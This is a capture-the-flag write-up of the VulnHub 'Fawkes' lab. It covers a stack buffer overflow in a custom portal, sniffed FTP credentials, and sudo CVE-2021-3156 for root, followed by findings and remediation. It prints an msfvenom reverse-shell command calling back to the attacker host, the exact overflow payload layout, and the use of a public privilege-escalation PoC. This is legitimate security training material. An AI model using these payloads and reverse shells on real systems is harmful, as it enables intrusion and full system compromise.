# HarryPotter: Fawkes (VulnHub) — Solved

- Target: VirtualBox VM `Fawkes` (NAT 10.0.2.15/24, gateway 10.0.2.2); reached from WSL2 Kali through a Windows OpenSSH reverse tunnel → WSL loopback (`18080` HTTP, `12222` host SSH, `12121` FTP, `19898` portal, `22222` container SSH) → VirtualBox NAT forwards (`8080→80`, `2222→22`, `2121→21`, `19898→9898`, `22222→2222`, plus `8443→443`, `15432→5432`, `13306→3306`)
- Date: 2026-12-26
- Result: **host root** (`uid=0(root) gid=0(root) groups=0(root),1000(neville)` on `Fawkes`), all 3 horcruxes captured

## Horcruxes / Flags

| File | Content |
|---|---|
| `/root/horcrux1.txt` (container `2b1599256ca6`, 63 bytes) | `horcrux_{NjogSGFSclkgUG90VGVyIGRFc1RyT3llZCBieSB2b2xEZU1vclQ=}` → `6: HaRrY PotTer dEsTrOyed by volDeMorT` |
| `/home/neville/horcrux2.txt` (host, 79 bytes) | `horcrux_{NzogTmFHaU5pIHRIZSBTbkFrZSBkZVN0cm9ZZWQgQnkgTmVWaWxsZSBMb25HYm9UVG9t}` → `7: NaGiNi tHe SnAke deStroYed By NeVille LonGboTTom` |
| `/root/horcrux3.txt` (host, 986 bytes) | ASCII art "Voldemort defeated" + `horcrux_{ODogVm9sRGVNb3JUIGRFZmVBdGVkIGJZIGhBcnJZIFBvVFRlUg==}` → `8: VolDeMorT dEfeAted bY hArrY PoTTeR` |

Full copy of `horcrux3.txt`: `artifacts/horcrux3.txt` (also reproduced in Appendix C of the report).

## Credentials / artefacts recovered

```
harry (container SSH, port 2222)    : HarrYp0tter@Hogwarts123   (plaintext in /home/harry/.mycreds.txt)
neville (host SSH, port 22)         : bL!Bsg3k                   (cleartext FTP capture / /opt/automated_ftp_login.sh; reused on host SSH)
container sudo                      : harry -> (ALL) NOPASSWD: ALL
host privilege escalation           : /usr/local/bin/sudo 1.8.27 (SUID root) -> CVE-2021-3156 "Baron Samedit"
server_hogwarts                     : sha256 126823e0f56c8e2ace0b7f744e55ec664c95db270e7a596bebe2c81f48b7c7b1
shellcode.bin (linux/x86 rev shell) : 95 bytes, sha256 5a8962a00dbff016b663de3446a0e60fc9a18ff08072101fdea050df578b472d
```

## Attack path

1. **Lab networking**
   - VM `Fawkes` uses VirtualBox NAT with persistent loopback forwards added via `VBoxManage setextradata`/`modifyvm --natpf1`:
     `http 8080→80`, `ssh 2222→22`, `https 8443→443`, `ftp 2121→21`, `crssh 22222→2222`, `portal 19898→9898`, `pg 15432→5432`, `mysql 13306→3306` (`127.0.0.1` host side).
   - WSL2 could not reach the Windows forwarded ports (host firewall, no admin), so WSL runs `sshd` on `2200` and the Windows OpenSSH client uses `lab3_ssh_config` (`tools/start_tunnel.ps1` launches it) with:
     `RemoteForward 127.0.0.1:18080→127.0.0.1:8080` (and the other forwards) plus `LocalForward 127.0.0.1:2122→127.0.0.1:19000` for the reverse-shell callback from `10.0.2.2:2122`.
   - From WSL: `nmap -sV -Pn -p 18080,12222,12121,22222,19898,15432,13306 127.0.0.1` → `vsftpd 3.0.3` (12121), `OpenSSH 7.9p1 Debian 10+deb10u2` (12222), `Apache httpd 2.4.38` (18080), unknown service (19898), `OpenSSH 8.4` (22222), `tcpwrapped` (13306, 15432).

2. **Web / FTP / portal reconnaissance**
   - `http://127.0.0.1:18080/` is a 97-byte static page showing `harry_potter_3.jpg` (412,638 bytes); `robots.txt` → 404; `ffuf` with `common.txt` found only `index.html` plus 403s (`.hta`, `.htaccess`, `.htpasswd`, `server-status`).
   - Anonymous FTP (`anonymous` / any password) lists one file: `server_hogwarts` (705,996 bytes, `-rwxr-xr-x`, dated 12 Apr 2021). `tools/ftp_download.py` retrieves it in binary mode (adds a temporary `pasv<port>` forward per PASV and removes it afterwards).
   - Port 9898 is the "Hogwart's magic portal" (banner lists spells `Wingardium Leviosa`, `Lumos`, `Expelliarmus`, `Alohomora`, `Avada Kedavra`; wrong input → `Oops!! you have given the wrong spell`).

3. **Binary analysis → portal exploit → `harry` (container)**
   - `server_hogwarts`: ELF32, Intel 80386, static, non-PIE (`0x08048000`), no canary, `GNU_STACK RWE` (NX disabled), unstripped.
   - `copy()` at `0x08049d57` does `strcpy` into `[ebp-0x6c]` (108 bytes); saved EIP at offset **112**; `jmp esp` at `0x08049d55`; `main` at `0x0804a0f3`, `performMagic` at `0x08049d82`.
   - Shellcode: `msfvenom -p linux/x86/shell_reverse_tcp LHOST=10.0.2.2 LPORT=2122 -b '\x00' -f raw -o shellcode.bin` (95 bytes).
   - Payload (227 bytes): `b'A'*112 + p32(0x08049d55) + b'\x90'*16 + shellcode`; `tools/exploit_portal.py 19898` sends it after the 222-byte banner; `cb_listener.py` in WSL receives the shell and pushes `stage1_container.sh`.
   - Shell: `uid=1000(harry) gid=1000(harry) groups=1000(harry)` on container `2b1599256ca6` (Alpine Linux 3.13.4, IP `172.17.0.2`, gateway `172.17.0.1`, host kernel 4.19.0-16-amd64).
   - `/home/harry/.mycreds.txt` → `HarrYp0tter@Hogwarts123`; `sudo -n -l` → `(ALL) NOPASSWD: ALL`. Bare `sudo -n id` fails (`command not found`) because of the secure `PATH`; `sudo -n /bin/sh -c '...'` works.

4. **Container root → horcrux 1 → clue**
   - `sudo -n /bin/sh -c 'id; ls -la /root; cat /root/horcrux1.txt; cat /root/note.txt'` → `uid=0(root)`.
   - `/root/horcrux1.txt` → `horcrux_{NjogSGFSclkgUG90VGVyIGRFc1RyT3llZCBieSB2b2xEZU1vclQ=}` (decodes `6: HaRrY PotTer dEsTrOyed by volDeMorT`).
   - `/root/note.txt`: "We have found that someone is trying to login to our ftp server by mistake. You are requested to analyze the traffic and figure out the user."
   - Service layout: `/opt/entrypoint.sh` runs `sudo -u harry /opt/run_server_hogwarts.sh &`, sshd, vsftpd and crond; `/etc/crontabs/harry` re-runs the runner every minute; `/etc/vsftpd.conf` has `anonymous_enable=YES`, `local_enable=YES`, `seccomp_sandbox=NO`.

5. **FTP capture → host SSH as `neville` → horcrux 2**
   - `/var/log/vsftpd.log` shows `[neville] FAIL LOGIN: Client "172.17.0.1"` every two minutes.
   - In-container `tcpdump -i eth0 -nn -A -s0 "tcp port 21"` (140 s, `tools/07_tcpdump_ftp.sh`) captured:
     `USER neville` / `PASS bL!Bsg3k` → `530 Login incorrect.`
   - Same password succeeds on host SSH (`ssh -p 12222 neville@127.0.0.1`): `uid=1000(neville)` on `Fawkes` (Debian GNU/Linux 10 buster, kernel 4.19.0-16-amd64).
   - `/home/neville/horcrux2.txt` → `horcrux_{NzogTmFHaU5pIHRIZSBTbkFrZSBkZVN0cm9ZZWQgQnkgTmVWaWxsZSBMb25HYm9UVG9t}` (decodes `7: NaGiNi tHe SnAke deStroYed By NeVille LonGboTTom`).
   - Host review: `/opt/automated_ftp_login.sh` holds `HOST=172.17.0.2`, `USER=neville`, `PASSWORD='bL!Bsg3k'`; host `/etc/vsftpd.conf` `anonymous_enable=YES`, `anon_root=/opt/ftp_share`; `docker-proxy` publishes ports 9898 and 2222.

6. **`neville` → host root (CVE-2021-3156) → horcrux 3**
   - `sudo -n -l` → password required; `find / -perm -4000` lists `/usr/local/bin/sudo` (`-rwsr-xr-x root root 581632`, 7 Apr 2021) → `Sudo version 1.8.27`; companion tools in `/usr/local/bin` and `/usr/local/sbin` (`sudoedit` symlink, `cvtsudoers`, `sudoreplay`, `sudo_logsrvd`, `sudo_sendlog`, `visudo`).
   - Host prerequisites: Python 3.7.3, gcc 8.3.0, glibc 2.28, `passwd: files`, `group: files`, no `/var/run/nscd/socket`.
   - Public NSS PoC from `worawit/CVE-2021-3156` adapted (`SUDO_PATH = b"/usr/local/bin/sudo"` → `tools/exploit_nss_lab3.py`), uploaded to `/tmp/exploit_nss.py`.
   - `mkdir -p /tmp/exp && cd /tmp/exp && python3 /tmp/exploit_nss.py < cmds.txt` → `uid=0(root) gid=0(root) groups=0(root),1000(neville)`; `cat /root/horcrux3.txt` → ASCII art + `horcrux_{ODogVm9sRGVNb3JUIGRFZmVBdGVkIGJZIGhBcnJZIFBvVFRlUg==}` (decodes `8: VolDeMorT dEfeAted bY hArrY PoTTeR`) + machine credits.
   - PoC creates `libnss_X/X1234.so.2` in the current working directory (`/tmp/exp`) and executes stdin commands in a root child.

7. **Evidence & cleanup**
   - Artefacts saved under `artifacts/`: `horcrux1.txt`, `horcrux2.txt`, `horcrux3.txt`, `server_hogwarts`, `shellcode.bin`, `harry_potter_3.jpg`, `lab3_key{,.pub}`, and 22 evidence files in `artifacts/evidence/` (nmap, ffuf, FTP session/capture, binary analysis, exploit output/transcript, container/host enumeration and logs, pre-exp, root exploit, cleanup checks).
   - Host cleanup via the same root primitive: `rm -rf /tmp/exp /tmp/exploit_nss.py /tmp/exploit_nss_lab3.py`; verified `ls -la /tmp` back to baseline, `/root` unreadable as `neville`, `horcrux2.txt` intact.
   - Container cleanup: removed `/home/harry/.ssh`, stray `/home/harry/~`, `/tmp/ftpcap.txt`, `/tmp/ftpcap.err`; `/tmp` empty; portal processes (`/opt/run_server_hogwarts.sh`, `/opt/server_hogwarts`) still running; `/root/horcrux1.txt` re-read via sudo to confirm intact.
   - Temporary `pasv*` VirtualBox forwards were removed after the FTP transfer (only the 8 persistent forwards remain).

## Notes / cleanup

- The VM `Fawkes` is left **running** with its 8 persistent loopback NAT forwards and no clean snapshot; reset it from the original OVA (or re-import) before practising again.
- Tester-created files were removed from both the host and the container; the target's own challenge weaknesses (the vulnerable portal, passwordless sudo, `.mycreds.txt`, the FTP login script, stale `/usr/local/bin/sudo`) were left as shipped.
- Tooling for reproduction is in `tools/`: `start_tunnel.ps1`, `ftp_download.py`, `exploit_portal.py`, `cb_listener.py`, `stage1_container.sh`, `paramiko_run.py`, `paramiko_upload.py`, `07_tcpdump_ftp.sh`, `08_host_enum.sh`, `10_upload_exploit.sh`, `11_root_exploit.sh`, `12_root_collect_cleanup.sh`, `exploit_nss_lab3.py`, plus all report build scripts.
- Full report with PoC, findings, CVSS scoring, remediation and appendices: `Fawkes_Penetration_Test_Report.docx` and `Fawkes_Penetration_Test_Report.pdf` (46 pages, PDF page numbers match the DOCX table of contents).

## Root cause & remediation

- **F-01 Critical 9.8 — unauthenticated stack buffer overflow in the magic portal (TCP 9898)** — `copy()` in `server_hogwarts` uses unbounded `strcpy` into a 108-byte stack buffer; non-PIE static ELF32, NX disabled, no canary → `jmp esp` + 95-byte reverse shell as `harry` (CWE-121, CWE-676).
  *Fix:* use a length-bounded copy; rebuild with PIE, `-fstack-protector-strong`, `-D_FORTIFY_SOURCE=2` and non-executable stack; do not publish the portal to untrusted networks.
- **F-02 High 8.4 — cleartext FTP credentials reused for host SSH access as `neville`** — `/opt/automated_ftp_login.sh` sends `neville:bL!Bsg3k` in plaintext to the container every two minutes; the same password works on host SSH (CWE-319, CWE-522).
  *Fix:* delete the script, rotate `neville`'s password, disable FTP, switch SSH to key-only authentication, monitor failed logins.
- **F-03 High 7.8 — passwordless sudo grants container root to `harry`** — `(ALL) NOPASSWD: ALL` in the container's sudoers (CWE-269).
  *Fix:* remove the rule, drop `sudo` from the image, run the portal as a dedicated unprivileged user with no privilege escalation.
- **F-04 High 7.8 — SUID `/usr/local/bin/sudo` 1.8.27 vulnerable to CVE-2021-3156 (Baron Samedit)** — out-of-tree setuid-root sudo from 2021 escaped package management → host root via public NSS PoC (CWE-122).
  *Fix:* remove the `/usr/local` sudo toolchain, rely on the patched distribution sudo (1.9.5p2+ / Debian security update), inventory and monitor `/usr/local`, remove unnecessary SUID bits.
- **F-05 Medium 5.3 — anonymous FTP exposes the vulnerable `server_hogwarts` binary** — `anonymous_enable=YES`, `anon_root=/opt/ftp_share`; listing serves the 705,996-byte unstripped binary (CWE-548, CWE-200).
  *Fix:* disable anonymous FTP, remove build artefacts from FTP roots, use SFTP/FTPS, strip and protect production binaries.
- **F-06 Medium 5.5 — plaintext password in world-readable `/home/harry/.mycreds.txt`** — `HarrYp0tter@Hogwarts123`, mode 0644, baked into the container image (CWE-312, CWE-256).
  *Fix:* delete the file from the image, rotate/lock the password, scan images and build contexts for secrets, use runtime secrets delivery.
- **F-07 Medium (not scored) — end-of-life platforms:** Debian 10 buster (LTS ended 30 June 2024), Alpine 3.13 (EOL 1 November 2022), kernel 4.19.0-16-amd64 (CWE-1104).
  *Fix:* rebuild on supported Debian 12/13 and a current Alpine/distroless base image, apply all security updates, add vulnerability management with patch SLAs.
- Additional hardening observations (O-01…O-05 in the report): anonymous FTP on host and container (`seccomp_sandbox=NO`); plaintext credential in `/opt/automated_ftp_login.sh` with a 2-minute retry loop; container cron respawns the portal every minute; Docker publishes 9898/2222 on `0.0.0.0` with no container hardening and a `docker`-group socket; stale `/usr/local` sudo toolchain outside dpkg.
